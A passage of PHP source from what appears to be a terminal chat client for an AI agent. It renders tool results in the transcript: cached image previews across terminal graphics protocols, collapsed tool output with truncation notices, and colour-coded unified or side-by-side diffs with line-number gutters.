        if (\count(self::$imageProbeMemo) >= self::IMAGE_PROBE_MAX) {
            array_shift(self::$imageProbeMemo);
        }
        self::$imageProbeMemo[$digest] = $dims;

        return $dims;
    }

    /**
     * Paint one image-bearing {@see ToolResult}'s bytes at the terminal's best
     * available protocol (§9 E3), following the exact pattern
     * `sugar-gallery/src/PosterCard.php` proves out.
     *
     * Two shapes come back out of sugar-image and they are composed
     * differently: an inline renderer (half-block / quarter-block / ASCII)
     * emits ordinary styled cells that go straight into the frame, while a
     * pixel-graphics renderer (Sixel / Kitty / iTerm2) emits an out-of-band
     * escape blob that would corrupt the line-diff if it were concatenated -
     * that one is handed to {@see ImageLayer::place()}, which parks the bytes
     * on the layer and returns a same-sized marker block to occupy the frame
     * instead. {@see Mosaic::isInline()} is the switch; the fallback ladder
     * behind it (Kitty > iTerm2 > Sixel > chafa > half-block) is
     * {@see Mosaic::auto()}'s job, already decided before this call.
     *
     * Returns '' when no {@see Mosaic} is wired - a {@see Chat} built without
     * one (any direct `new Chat(...)`, as opposed to `Cli\Bootstrap::chat()`)
     * has no probed capability, and guessing a protocol for an unprobed
     * terminal would spray raw escape bytes at a terminal that cannot decode
     * them. The result's own text still renders; only the picture is skipped.
     *
     * Decoding is wrapped because `view()` runs on every frame and must never
     * throw: bytes reach here straight from a tool (possibly truncated, a
     * non-image, or a format this build of ext-gd cannot decode), and a
     * corrupt screenshot must cost one line of the transcript, not the
     * session.
     *
     * Successful encodes are memoized in {@see $imageCache} because this runs
     * on every frame; only the (cheap) {@see ImageLayer::place()} registration
     * is redone per frame, since placement ids are positional to the frame
     * being built. The header probe is memoized too - one digest-keyed
     * {@see imageDimensions()} lookup per picture (B-41), reused for the cache
     * key and both dimensions legs - so a repaint parses nothing. A failure is
     * deliberately NOT stored (B-63): a transient decode fault (an ext-gd blip,
     * a momentary ladder glitch) must not pin the degraded line for the
     * entry's cache lifetime, and re-rendering the note is cheap - bad bytes
     * throw at the decode step, never at the encode the memo exists to absorb.
     *
     * @param int $imageRows tallest box to encode at. The height derived from
     *                       the aspect ratio is clamped to it so one tall source
     *                       (a full-page screenshot is easily 100+ cells high)
     *                       cannot blow up the encode cost for rows that
     *                       {@see renderView()}'s tail-clipping then discards.
     */
    private static function renderToolImage(ToolResult $result, Theme $theme, int $width, ImageLayer $images, ?Mosaic $mosaic, int $imageRows): string
    {
        if ($mosaic === null) {
            return '';
        }

        $bytes = (string) $result->imageBytes;
        // Never wider than the pane: a marker block wider than $width would
        // take fitToPane()'s wrap branch, whose rtrim deletes the padding the
        // runtime paints the picture over. The content width can now be as
        // small as 1 (audit 15b-09), so the old floor of 8 is gone.
        $cols = max(1, min(self::IMAGE_COLS, $width));
        // One digest, one header probe per picture (B-41): the memoized dims
        // feed the cache key below and both dimensions legs, so a repaint of
        // the same bytes parses nothing.
        $digest = hash('xxh3', $bytes);
        $dims = self::imageDimensions($digest, $bytes);
        $rows = self::imageRows($dims, $cols, $imageRows);
        // A-06: protocol() names the PROTOCOL; the ascii colour arms share
        // 'ascii', so modeDetail() rides the key to keep ansi256 vs
        // truecolor encodings from cross-serving on a /rendermode switch.
        $detail = $mosaic->modeDetail();
        $key = $digest . ':' . $cols . 'x' . $rows . ':' . $mosaic->protocol() . ($detail === null ? '' : ':' . $detail);

        if (isset(self::$imageCache[$key])) {
            $hit = self::$imageCache[$key];
            // Re-insert so eviction drops the picture that scrolled away, not
            // the one being repainted every frame.
            unset(self::$imageCache[$key]);
            self::$imageCache[$key] = $hit;
        } else {
            try {
                $hit = ['ok' => true, 'body' => $mosaic->render(ImageSource::fromString($bytes), $cols, $rows)];
            } catch (\Throwable $e) {
                $hit = ['ok' => false, 'body' => self::dim($theme)
                    ->render('🖼 ' . Lang::t('tui.tool.image_unavailable', ['error' => self::oneLine($e->getMessage())]))];
            }

            if ($hit['ok']) {
                // B-63: only successes memoize. Caching the degraded line
                // would pin a transient failure to this picture until the
                // entry rotates out of the LRU; the retry is cheap and lets
                // the next frame recover on its own.
                self::$imageCache[$key] = $hit;
                if (\count(self::$imageCache) > self::IMAGE_CACHE_MAX) {
                    array_shift(self::$imageCache);
                }
            }
        }

        if (!$hit['ok']) {
            return $hit['body'];
        }

        // a11y-F7: the picture always lands with a text alternative, so a
        // screen reader, a copy-out, or a terminal that silently drops the
        // pixel protocol still learns what is there. Built per call, never
        // cached: the cache key is picture-only by design and the row depends
        // on the pane width and theme of the frame being built. The dimensions
        // leg rides the probe above - the alt line parses nothing.
        $alt = self::imageAltLine($result, $theme, $width, $mosaic, $dims);

        return $alt . "\n" . ($mosaic->isInline() ? $hit['body'] : $images->place($hit['body'], $cols, $rows));
    }

    /**
     * The dim text alternative that rides every landed {@see renderToolImage()}
     * preview: `image: shot.png (20×10, render kitty)`.
     *
     * a11y-F7: a rendered picture is invisible to anything that reads a
     * transcript as text. The row names the file when the source has one, the
     * source's pixel dimensions when the header is readable, and the render
     * mode that actually painted it (protocol plus {@see Mosaic::modeDetail()}
     * for the colour arms that share one protocol name) — the same vocabulary
     * {@see collapsedImageNotice()} established.
     *
     * One logical row, cut with the shared ellipsising clip so a narrow pane
     * never sees a wrapped description. The whole row is the catalogued
     * `tui.tool.image_shown` template; `{file}` carries its own leading
     * space when a path is known (empty when not), and `{details}` joins the
     * dimensions and render-mode legs. The pixel dimensions arrive in $dims -
     * the {@see imageDimensions()} result the caller already memoized - rather
     * than a fresh header parse per repaint (B-41).
     */
    private static function imageAltLine(ToolResult $result, Theme $theme, int $width, Mosaic $mosaic, ?array $dims): string
    {
        $path = $result->imagePath;
        $file = $path === null || $path === '' ? '' : self::oneLine(basename($path));
        // The dimensions leg rides the caller's memoized probe; an unreadable
        // header costs the dimensions leg, never a lie.
        $dimensions = $dims === null ? '' : "{$dims[0]}×{$dims[1]}";

        $detail = $mosaic->modeDetail();
        $mode = self::oneLine($mosaic->protocol()) . ($detail === null ? '' : ':' . self::oneLine($detail));

        $parts = $dimensions === '' ? [] : [$dimensions];
        $parts[] = 'render ' . $mode;

        return self::dim($theme)->render(self::clipWithEllipsis(
            Lang::t('tui.tool.image_shown', [
                'file' => $file === '' ? '' : ' ' . $file,
                'details' => implode(', ', $parts),
            ]),
            max(1, $width),
        ));
    }

    /**
     * Cell height for an image of $dims pixel dimensions drawn $cols wide,
     * clamped to $budget.
     *
     * Split out of {@see renderToolImage()} so the dimension arithmetic stays
     * outside that method's cache lookup - the height is part of the cache
     * key, so it has to be known before the key is built - and the dimensions
     * arrive pre-parsed from {@see imageDimensions()} rather than a fresh
     * header read per repaint (B-41).
     *
     * Falls back to a square box when $dims is null (unreadable header): the
     * real decode is about to fail anyway, and this only has to produce a
     * stable cache key for that failure.
     */
    private static function imageRows(?array $dims, int $cols, int $budget): int
    {
        $aspect = $dims === null ? 1.0 : $dims[0] / $dims[1];

        // Cells are about twice as tall as they are wide, so the /2 is what
        // keeps a square image square rather than doubled in height.
        return max(1, min((int) round($cols / $aspect / 2), $budget));
    }

    /**
     * One tool result's body under the collapse/expand policy documented on
     * {@see renderToolResults()}: verbatim when expanded, a faint one-line
     * "N lines hidden" affordance when a collapsed call's body is worth
     * hiding, and a {@see collapseToolOutput()}-clipped excerpt (plus
     * trailer) when it is not.
     *
     * @param bool $keepWhenCollapsed the body survives collapsing (clipped
     *                                rather than hidden) because it is the
     *                                thing the user is looking for: an error's
     *                                reason, or the caption of a picture whose
     *                                own rendering is collapsed alongside it
     */
    private static function renderToolBody(string $body, bool $keepWhenCollapsed, bool $isExpanded, Theme $theme): string
    {
        if ($isExpanded) {
            return $body;
        }

        if (!$keepWhenCollapsed) {
            return self::hiddenBodyHint(substr_count($body, "\n") + 1, $theme);
        }

        $collapsed = self::collapseToolOutput($body, self::toolOutputPreviewLines(), self::TOOL_OUTPUT_MAX_CHARS);
        if (!$collapsed['overflow']) {
            return $collapsed['output'];
        }

        // Same count the hidden-body row reports: total lines less the lines
        // kept. A character clip inside the kept lines can leave nothing whole
        // hidden, in which case the count-free notice is the honest one.
        $hidden = (substr_count($body, "\n") + 1) - (substr_count($collapsed['output'], "\n") + 1);
        $notice = $hidden > 0
            ? Lang::t('tui.tool.output_truncated_lines', ['count' => $hidden])
            : Lang::t('tui.tool.output_truncated');

        return $collapsed['output'] . "\n" . self::dim($theme)->render($notice);
    }

    /**
     * The settled tool row's body leg, memoized (cc-review-1111 M-9): scrub
     * the raw output once per distinct content/state pair instead of once
     * per frame, mirroring {@see renderDiff()}'s settled-diff memo.
     *
     * The key folds every input that changes the painted bytes: the raw
     * body's hash (the sanitizer and the clip are pure over it), the two
     * per-row states the caller resolved, the ambient preview-line budget
     * from {@see toolOutputPreviewLines()}, the character budget, and the
     * locale — both the truncated trailer and (defensively) any hidden-row
     * wording run through `Lang::t`. An empty scrubbed body renders as the
     * empty string and is stored as such, exactly reproducing the call
     * site's former `if ($body !== '')` skip.
     */
    private static function settledToolBody(string $rawBody, bool $keepWhenCollapsed, bool $isExpanded, Theme $theme): string
    {
        if (self::$toolBodyMemoTheme?->get() !== $theme) {
            self::$toolBodyMemo = [];
            self::$toolBodyMemoTheme = \WeakReference::create($theme);
        }

        $key = strlen($rawBody) . ':' . hash('xxh128', $rawBody)
            . ':' . ($isExpanded ? '1' : '0')
            . ':' . ($keepWhenCollapsed ? '1' : '0')
            . ':' . self::toolOutputPreviewLines()
            . ':' . self::TOOL_OUTPUT_MAX_CHARS
            . ':' . \SugarCraft\Core\I18n\T::locale();

        if (isset(self::$toolBodyMemo[$key])) {
            // LRU touch: a served entry becomes the youngest.
            $hit = self::$toolBodyMemo[$key];
            unset(self::$toolBodyMemo[$key]);

            return self::$toolBodyMemo[$key] = $hit;
        }

        $body = self::untrusted($rawBody);
        $rendered = $body === '' ? '' : self::renderToolBody($body, $keepWhenCollapsed, $isExpanded, $theme);

        self::$toolBodyMemo[$key] = $rendered;
        if (\count(self::$toolBodyMemo) > self::TOOL_BODY_MEMO_MAX) {
            unset(self::$toolBodyMemo[array_key_first(self::$toolBodyMemo)]);
        }

        return $rendered;
    }

    /** The faint "N lines hidden" row that stands in for a collapsed body. */
    private static function hiddenBodyHint(int $count, Theme $theme): string
    {
        return self::dim($theme)->render(Lang::t($count === 1 ? 'tui.tool.hidden_line' : 'tui.tool.hidden_lines', ['count' => $count]));
    }

    /**
     * How many rows `untrusted($raw)` has, or 0 when it is empty: the only
     * facts a hidden tool body puts on screen. Memoized in
     * {@see $hiddenBodyMemo} by a hash of the raw body (audit 15b-10).
     *
     * Every tool row in the transcript is rebuilt on every frame, and most
     * of them are collapsed. Sanitizing each one's output again on each frame
     * was the largest cost left in {@see renderHistory()} when this count was
     * first memoized, and a tool body is the one input in a transcript that
     * can be megabytes. Hashing the raw body is much cheaper than sanitizing
     * it, and the sanitizer is a pure function, so the count is too. The
     * rows whose bodies ARE painted — expanded, or kept while collapsed —
     * are memoized whole by {@see settledToolBody()} (M-9), and a settled
     * diff by {@see renderDiff()}'s memo (M-12), so no per-frame full-body
     * sweep remains on a settled row.
     */
    private static function hiddenBodyLineCount(string $raw): int
    {
        if ($raw === '') {
            return 0;
        }
        $key = strlen($raw) . ':' . hash('xxh128', $raw);
        if (isset(self::$hiddenBodyMemo[$key])) {
            return self::$hiddenBodyMemo[$key];
        }

        $body = self::untrusted($raw);
        $count = $body === '' ? 0 : substr_count($body, "\n") + 1;
        if (\count(self::$hiddenBodyMemo) >= self::MARKDOWN_MEMO_MAX) {
            self::$hiddenBodyMemo = \array_slice(self::$hiddenBodyMemo, self::MARKDOWN_MEMO_MAX >> 1, null, true);
        }

        return self::$hiddenBodyMemo[$key] = $count;
    }

    /**
     * Clip a tool's raw output to at most $maxLines lines AND $maxChars
     * characters, reporting whether anything was dropped (
     * §1 E5).
     *
     * Deliberately a pure function over plain strings - no Theme, no Style,
     * no Chat - so the clipping policy is unit-testable on its own and can be
     * reused by any other surface that has to show tool output.
     *
     * The line budget is applied before the character budget so a result that
     * is short in lines but enormous in one of them still gets clipped; both
     * limits set `overflow`. The character budget is measured in DISPLAY CELLS
     * ({@see Width::of()}) and cut on grapheme clusters with inline ANSI
     * preserved ({@see Width::truncateAnsi()}). Every other width budget in the
     * renderer is in cells; the previous mb_* count was per CODEPOINT, so the
     * fold point drifted by script — a CJK or emoji tool dump folded at roughly
     * double its visible length relative to ASCII. For plain ASCII (and for a
     * precomposed character like "é", one codepoint and one cell) the two
     * counts agree, so the common path is byte-for-byte unchanged. A byte-wise
     * cut is still never used: it could split a codepoint and put a lone
     * continuation byte on the terminal wire.
     *
     * @param int $maxLines Maximum lines to keep; values below 1 are treated as 1
     * @param int $maxChars Maximum visible cells to keep; values below 1 are treated as 1
     *
     * @return array{output: string, overflow: bool}
     */
    public static function collapseToolOutput(string $output, int $maxLines, int $maxChars): array
    {
        if ($output === '') {
            return ['output' => '', 'overflow' => false];
        }

        $maxLines = max(1, $maxLines);
        $maxChars = max(1, $maxChars);

        $overflow = false;
        $rows = preg_split('/\r\n|\r|\n/', $output) ?: [];
        if (count($rows) > $maxLines) {
            $rows = array_slice($rows, 0, $maxLines);
            $overflow = true;
        }

        $clipped = implode("\n", $rows);
        if (Width::of($clipped) > $maxChars) {
            $clipped = Width::truncateAnsi($clipped, $maxChars);
            $overflow = true;
        }

        return ['output' => $clipped, 'overflow' => $overflow];
    }

    /**
     * Paint a raw unified diff (`--- a/…` / `+++ b/…` / `@@ … @@` / ` `+`/`-`
     * lines, exactly what `diff -u` emits) as a bordered, colour-coded block.
     *
     * Additions/removals are coloured with bare ANSI green/red rather than a
     * {@see Theme} field: every theme in the palette agrees on what "added"
     * and "removed" look like, and the diff has to stay readable even under
     * the `ansi` theme, which has no room for two more accent colours.
     *
     * Each row is prefixed with a faint old-file/new-file line-number gutter
     * ({@see DiffGutter}) so a reviewer can tell which line of the file a
     * change lands on - a raw `diff -u` body only says *what* changed.
     *
     * Every line is {@see Sanitize::untrusted()}-stripped before display -
     * diff bodies are verbatim file contents, so an edited file containing a
     * raw ESC would otherwise forge SGR straight onto the terminal wire - then
     * hard-truncated to $width so the frame keeps its one-logical-line-per-row
     * invariant (sugar-core's Renderer repaints by absolute row; a wrapped
     * line silently shifts every row below it). Sanitising happens BEFORE the
     * gutter is computed, so the marker column the numbering reads is the same
     * one that ends up on screen. Tabs are expanded in the same pass, for the
     * width reason spelled out at the call site. The row count is capped at
     * {@see self::DIFF_MAX_ROWS} with a trailer for the same reason
     * {@see render()} tail-clips: a 400-line diff must not evict the
     * conversation it belongs to.
     *
     * Two layouts (C-TUI-2.c): `diffStyle` picks unified or side-by-side, with
     * `auto` splitting at {@see DIFF_SPLIT_MIN_COLS} or wider; both paints run
     * through {@see renderDiffBody()}, which tints each body row's tokens in
     * the current file's language while the marker column keeps its
     * add/remove colour. The one-logical-row width invariant is load-bearing
     * for BOTH layouts — an over-wide row is the PR #1403 collision class.
     */
    private static function renderDiff(string $diff, Theme $theme, int $width): string
    {
        // M-12: the settled render is content-addressed. The theme guard runs
        // first so a theme swap drops the stale renders before anything reads
        // them; everything ambient this body reads below is folded into the key.
        if (self::$diffMemoTheme?->get() !== $theme) {
            self::$diffMemo = [];
            self::$diffMemoTheme = \WeakReference::create($theme);
        }

        // Length plus a 128-bit hash for the bytes (the markdown memo's key
        // discipline: a key costs O(1) memory per settled diff), then width,
        // the UiSettings row cap and style, the screen-reader border flag and
        // the Lang::t trailer locale — the complete ambient census of the body
        // below, so no setting change can ever serve a stale frame.
        $key = $width . ':' . strlen($diff) . ':' . hash('xxh128', $diff)
            . ':' . self::diffStyle() . ':' . self::diffPreviewRows()
            . ':' . (ScreenReaderMode::enabled() ? '1' : '0')
            . ':' . \SugarCraft\Core\I18n\T::locale();

        if (isset(self::$diffMemo[$key])) {
            $hit = self::$diffMemo[$key];
            // Move to the most-recently-used end.
            unset(self::$diffMemo[$key]);
            return self::$diffMemo[$key] = $hit;
        }

        // Border (2 cols) + padding(0, 1) (2 cols) sit outside the text.
        // Floored at 1, not 8: with an 8-cell floor the box was 12 cells wide
        // in any pane narrower than that, and fitToPane() then wrapped its
        // border rows apart (audit 15b-09). Every Width call below takes a
        // budget of at least 1, and none of them is Width::wrap().
        $inner = max(1, $width - 4);

        $rows = preg_split('/\r\n|\r|\n/', rtrim($diff, "\r\n")) ?: [];
        $maxRows = self::diffPreviewRows();
        $overflow = count($rows) - $maxRows;
        if ($overflow > 0) {
            $rows = array_slice($rows, 0, $maxRows);
        }

        // TAB has to be expanded HERE, before anything measures a row.
        // sugar-core's Sanitize::untrusted() deliberately preserves TAB, and
        // Width::string("\t") is 0 - but sugar-style' Style::render()
        // expands every tab to tabWidth spaces before it does its own width
        // work (Style.php:969). So a tab-indented row (Go, Makefiles, C) is
        // budgeted 0 cells and painted 4, and the frame emits a row wider than
        // the viewport - the PR #1403 failure class, where sugar-core's
        // absolute cursorTo() repaint turns an over-wide row into a status-bar
        // collision. The expansion width is read off a default Style rather
        // than written as a literal so it cannot drift from the styles below,
        // which are default-constructed the same way.
        $tab = str_repeat(' ', Style::new()->getTabWidth());
        $rows = array_map(
            static fn (string $row): string => str_replace("\t", $tab, self::untrusted($row)),
            $rows,
        );

        $gutterStyle = self::dim($theme);
        $highlighter = new RegexHighlighter();

        // C-TUI-2.c (GAP-UI-05): a wide enough viewport paints hunks
        // side-by-side, removals against additions, each half with its own
        // line-number column. `unified` opts out; `auto` (the default) splits
        // only past the threshold, which is measured against the FRAME width
        // — the inner budget is the split math's own concern below.
        $style = self::diffStyle();
        $split = $style === 'split'
            || ($style === 'auto' && $width >= self::DIFF_SPLIT_MIN_COLS);

        if ($split) {
            $body = $inner;
            $blankPrefix = '';
            $painted = self::renderDiffSplitRows($rows, $theme, $inner, $gutterStyle, $highlighter);
        } else {
            // On a viewport too narrow to spare the columns, the diff text itself
            // is worth more than knowing its line numbers - drop the gutter rather
            // than truncate every row down to its marker.
            $gutter = DiffGutter::forDiff($rows);
            if ($inner - $gutter->width < self::DIFF_MIN_BODY_COLS) {
                $gutter = DiffGutter::none(count($rows));
            }

            // Computed from the un-narrowed rows, and separately from $gutter, so
            // that dropping the gutter for a narrow viewport does not also change
            // how the body is coloured.
            $headers = DiffGutter::fileHeaders($rows);

            // C-TUI-2.c (GAP-UI-04): each row's body is tinted by the tokens
            // of the file it belongs to — the language travels with the
            // `--- `/`+++ `/`diff --git ` headers the walk below tracks.
            $languages = self::diffRowLanguages($rows, $headers);

            $body = $inner - $gutter->width;
            $blankPrefix = $gutter->blank;

            $painted = [];
            foreach ($rows as $i => $row) {
                $text = Width::truncate($row, $body);
                $prefix = $gutter->prefixes[$i];
                $painted[] = ($prefix === '' ? '' : $gutterStyle->render($prefix))
                    . ($headers[$i]
                        ? self::styleDiffLine($text, $theme, true)->render($text)
                        : self::renderDiffBody($text, $theme, $languages[$i], $highlighter));
            }
        }

        if ($overflow > 0) {
            $trailer = Width::truncate(Lang::t($overflow === 1 ? 'tui.tool.more_diff_line' : 'tui.tool.more_diff_lines', ['count' => $overflow]), $body);
            $painted[] = $gutterStyle->render($blankPrefix . $trailer);
        }

        $rendered = self::$diffMemo[$key] = Style::new()
            ->border(ScreenReaderMode::border(Border::normal()))
            ->borderForeground($theme->border)
            ->padding(0, 1)
            ->render(implode("\n", $painted));

        if (\count(self::$diffMemo) > self::DIFF_MEMO_MAX) {
            unset(self::$diffMemo[array_key_first(self::$diffMemo)]);
        }

        return $rendered;
    }

    /**
     * Split paint of a diff block ({@see renderDiff()}, C-TUI-2.c). File
     * headers, hunk headers and any hunk the split cannot be trusted with ride
     * full-width; trusted hunks arrive as
     *
     *     oldnum│ - removed    │ newnum│ + added
     *
     * paired by sugar-diff's {@see SideBySideFormat}. The width law (PR #1403)
     * holds by construction: each row is at most 2*sideGutter + 2*halfBody + 1
     * divider cells, and halfBody is `intdiv` of exactly that leftover — so
     * nothing can exceed $inner, which is what keeps the border box within
     * $width and the absolute-cursorTo repaint sane.
     *
     * @param list<string> $rows already sanitised and tab-expanded
     * @return list<string> painted rows, no border
     */
    private static function renderDiffSplitRows(array $rows, Theme $theme, int $inner, Style $gutterStyle, RegexHighlighter $highlighter): array
    {
        $headers = DiffGutter::fileHeaders($rows);
        $languages = self::diffRowLanguages($rows, $headers);

        $painted = [];
        $count = count($rows);
        $i = 0;
        while ($i < $count) {
            $row = Width::truncate($rows[$i], $inner);
            if ($headers[$i]) {
                $painted[] = self::styleDiffLine($row, $theme, true)->render($row);
                $i++;
                continue;
            }
            if (!DiffGutter::isHunkHeader($rows[$i])) {
                $painted[] = self::renderDiffBody($row, $theme, $languages[$i], $highlighter);
                $i++;
                continue;
            }

            $start = $i;
            $body = [];
            $annotated = false;
            $i++;
            while ($i < $count && !$headers[$i] && !DiffGutter::isHunkHeader($rows[$i])) {
                // "\ No newline at end of file" annotates the row above it.
                // Side-by-side would have to decide which half to hang it on;
                // unified keeps it glued to its line, so an annotated hunk
                // stays unified whole.
                $annotated = $annotated || str_starts_with($rows[$i], '\\');
                $body[] = $rows[$i];
                $i++;
            }

            $splitHunk = $annotated
                ? null
                : self::renderDiffSplitHunk($rows[$start], $body, $theme, $inner, $gutterStyle, $highlighter, $languages[$start]);
            if ($splitHunk !== null) {
                array_push($painted, ...$splitHunk);
                continue;
            }

            // Fallback for this hunk only — full-width unified-styled rows,
            // every one of them: nothing is ever dropped, which is what the
            // trust guard exists to protect.
            for ($j = $start; $j < $i; $j++) {
                $painted[] = self::renderDiffBody(Width::truncate($rows[$j], $inner), $theme, $languages[$j], $highlighter);
            }
        }

        return $painted;
    }

    /**
     * Pair one hunk with {@see SideBySideFormat} and paint it side-by-side,
     * or return null when the pairing cannot be trusted: the format's scanner
     * disagreeing with our classification (any parsed line missing from the
     * pairing would silently vanish from the paint), or the two number
     * columns leaving less than {@see DIFF_SPLIT_MIN_SIDE_COLS} per half.
     *
     * @param list<string> $body
     * @return ?list<string>
     */
    private static function renderDiffSplitHunk(string $header, array $body, Theme $theme, int $inner, Style $gutterStyle, RegexHighlighter $highlighter, ?string $language): ?array
    {
        if (!DiffGutter::isNumberableHunk($header)) {
            return null;
        }

        $pairs = SideBySideFormat::fromUnified($header . "\n" . implode("\n", $body) . "\n");

        $seen = [];
        $highest = 0;
        foreach ($pairs as $pair) {
            // Context rides both sides as the SAME Line instance, so unique
            // object ids count every input line exactly once.
            foreach ([$pair->left, $pair->right] as $line) {
                if ($line !== null) {
                    $seen[spl_object_id($line)] = true;
                }
            }
            $highest = max($highest, $pair->left === null ? 0 : $pair->left->oldNumber, $pair->right === null ? 0 : $pair->right->newNumber);
        }

        if (count($seen) !== count($body)) {
            return null;
        }

        $digits = $highest === 0 ? 0 : strlen((string) $highest);
        $side = DiffGutter::sideWidth($digits);
        $half = intdiv($inner - 2 * $side - 1, 2);
        if ($half < self::DIFF_SPLIT_MIN_SIDE_COLS) {
            return null;
        }

        $painted = [self::renderDiffBody($header, $theme, $language, $highlighter)];
        foreach ($pairs as $pair) {
            $leftPrefix = DiffGutter::sidePrefix($pair->left?->oldNumber, $digits);
            $rightPrefix = DiffGutter::sidePrefix($pair->right?->newNumber, $digits);
            $painted[] = ($leftPrefix === '' ? '' : $gutterStyle->render($leftPrefix))
                . self::renderDiffHalf($pair->left, $theme, $language, $highlighter, $half)
                . $gutterStyle->render(ScreenReaderMode::glyph('│'))
                . ($rightPrefix === '' ? '' : $gutterStyle->render($rightPrefix))
                . self::renderDiffHalf($pair->right, $theme, $language, $highlighter, $half);
        }

        return $painted;
    }

    /**
     * One half of a split pair: marker column restored from the line kind,
     * truncated into the half's budget, tinted like any body row, then padded
     * out to exactly $half cells. Every half — a null side (a deletion has no
     * new-file line and vice versa) included — is $half cells wide, so the
     * centre divider stays put across the hunk.
     */
    private static function renderDiffHalf(?DiffLine $line, Theme $theme, ?string $language, RegexHighlighter $highlighter, int $half): string
    {
        if ($line === null) {
            return str_repeat(' ', $half);
        }

        $marker = match ($line->kind) {
            LineKind::Delete => '-',
            LineKind::Insert => '+',
            default => ' ',
        };

        $text = Width::truncate($marker . $line->text, $half);

        // The pad rides outside the tint: it is filler, not diff content, and
        // it is measured on the plain text by display width because a short
        // line — or a wide glyph the cut could not split — leaves the half
        // narrower than its budget, which would drag the divider left.
        return self::renderDiffBody($text, $theme, $language, $highlighter)
            . str_repeat(' ', max(0, $half - Width::string($text)));
    }

    /**
     * Paint one diff-body row: the marker column keeps its add/remove/context
     * colour from {@see styleDiffLine()}, and the text after it is tinted per
     * token in the file's language (C-TUI-2.c). Token classes map
     * onto the theme's markdown syntax slots — the same vocabulary code fences
     * wear — so a diff and the rendered file agree on what a string or a
     * keyword looks like. With no language (unknown extension, /dev/null, no
     * file header at all) the row paints exactly as before this feature.
     */
    private static function renderDiffBody(string $row, Theme $theme, ?string $language, RegexHighlighter $highlighter): string
    {
        $style = self::styleDiffLine($row, $theme, false);
        if ($language === null) {
            return $style->render($row);
        }

        $marker = $row === '' ? ' ' : substr($row, 0, 1);
        if ($marker !== ' ' && $marker !== '+' && $marker !== '-') {
            return $style->render($row);
        }

        $spans = $highlighter->tokenize(substr($row, 1), $language);
        if ($spans === [] || (count($spans) === 1 && $spans[0]->kind === TokenKind::Plain)) {
            // Nothing to tint: paint the whole row in one run, byte-identical
            // to the pre-C-TUI-2.c single-style rendering.
            return $style->render($row);
        }

        $painted = $style->render($marker);
        foreach ($spans as $span) {
            $spanStyle = match ($span->kind) {
                TokenKind::Comment => $theme->markdown->comment,
                TokenKind::StringToken => $theme->markdown->string,
                TokenKind::Keyword => $theme->markdown->keyword,
                TokenKind::Number => $theme->markdown->number,
                default => null,
            } ?? $style;
            $painted .= $spanStyle->render($span->text);
        }

        return $painted;
    }

    /**
     * The language each row's body should be tinted in, travelling with the
     * file headers exactly like the numbers travel with {@see DiffGutter}:
     * every `diff --git ` row restarts the verdict (so a second file never
     * wears the first one's colours even when its own name is unreadable),
     * and a `--- `/`+++ ` side that resolves to nothing — the `/dev/null` of
     * an added or deleted file — keeps the other side's language rather than
     * losing it.
     *
     * @param list<string> $rows
     * @param list<bool> $headers
     * @return list<?string>
     */
    private static function diffRowLanguages(array $rows, array $headers): array
    {
        $languages = [];
        $current = null;
        foreach ($rows as $i => $row) {
            if ($headers[$i]) {
                $found = self::diffPathLanguage($row);
                $current = str_starts_with($row, 'diff --git ') ? $found : ($found ?? $current);
            }
            $languages[$i] = $current;
        }

        return $languages;
    }

    /** A file-header row's path, mapped to a language (null for unknown). */
    private static function diffPathLanguage(string $row): ?string
    {
        if (str_starts_with($row, '+++ ') || str_starts_with($row, '--- ')) {
            $path = substr($row, 4);
        } elseif (str_starts_with($row, 'diff --git ')) {
            $tokens = preg_split('/\s+/', trim(substr($row, 11))) ?: [];
            $path = '';
            foreach ($tokens as $token) {
                if (str_starts_with($token, 'b/')) {
                    $path = $token;
                }
            }
        } else {
            return null;
        }

        // git appends a timestamp after the name, separated by whitespace
        // (tabs were already expanded to spaces upstream).
        $path = preg_split('/\s+/', trim($path))[0] ?? '';
        if (str_starts_with($path, 'a/') || str_starts_with($path, 'b/')) {
            $path = substr($path, 2);
        }

        return RegexHighlighter::languageForPath($path);
    }

    /**
     * The subdued colour for transcript chrome: thoughts, tool rows, tool-body
     * hints, the running placeholder, invocation args and the diff gutter.
     *
     * The theme's `systemLabel` WITHOUT SGR 2 (faint). Faint used to be layered
     * on top, and it is applied by the terminal after the fact — roughly halving
     * the colour's brightness — so the text landed far under the
     * {@see Theme::CONTRAST_MIN} that `systemLabel` was projected to clear, where
     * no contrast test could see it. On dracula that turned thinking and tool
     * rows into a barely-legible slate. The projected colour alone is already
     * the subordinate grey; the terminal does not get to darken it further.
     *
     * Menu hints and the input's ghost suggestion keep their faint on purpose:
     * they are placeholders, not content the user has to read back.
     */
    private static function dim(Theme $theme): Style
    {
        return Style::new()->foreground($theme->systemLabel);
    }

    /**
     * The head style of a transcript row (W7-B): the dim label style the row
     * always wore, or the theme's ACTIVE vocabulary — shellPrimary + bold,
     * the same one the menu-bar dropdown's selected item and the session
     * picker's selected row wear — when the settled `Ctrl+F` cursor stands
     * on this row's unit.
     *
     * The style rides the row's EXISTING span: no cell is added, no glyph
     * prepended, so the width laws (fitToPane/hardFit/PaneWidthInvariant)
     * and the zone `str_contains()` contract all see the same text they saw
     * before — the click zone keeps pointing at the row it registered, and
     * the ASCII profile needs no '>' marker because sugar-style's SGR writer
     * drops colour per-colour while TEXT attributes survive: the highlight
     * degrades to BOLD vs plain, distinguishable at zero cells of cost.
     * (Under the NoTty profile every SGR is stripped and no styled row in
     * the app is distinguishable — the highlight is no worse off than the
     * menu bar's own selection.)
     */
    private static function toolRowStyle(Theme $theme, bool $focused): Style
    {
        if (!$focused) {
            return self::dim($theme);
        }

        return Style::new()->foreground($theme->shellPrimary)->bold();
    }

    /**
     * Whether the settled row cursor (W7-B) names this row-key. Identity, not
     * position: the same contract {@see Chat::$expanded} is keyed by, so one
     * gesture's target never disagrees with another's.
     */
    private static function isFocusedToolRow(string $key, RenderFrame $frame): bool
    {
        $keys = $frame->focusedToolRowKeys();
        $focused = $keys !== [] && in_array($key, $keys, true);
        if (self::$blockDeps !== null) {
            self::$blockDeps[] = ['f', $key, $focused];
        }

        return $focused;
    }

    /**
     * The label a UI-only {@see Message::notice()} row opens with, in place of
     * the `system: ` an agent-visible system row carries - see {@see notice()}.
     */
    private const NOTICE_ROW_LABEL = 'tui.chat.notice_label';

    /**
     * The label a UI-only ASSISTANT row opens with (ISS-097) - the local
     * half of a conversation the model never sees: a slash command's reply,
     * a background notice echo. Sits beside {@see NOTICE_ROW_LABEL}'s System
     * counterpart; anything before was painted under the model's own
     * `assistant` label.
     */
    private const LOCAL_ROW_LABEL = 'tui.chat.local_label';

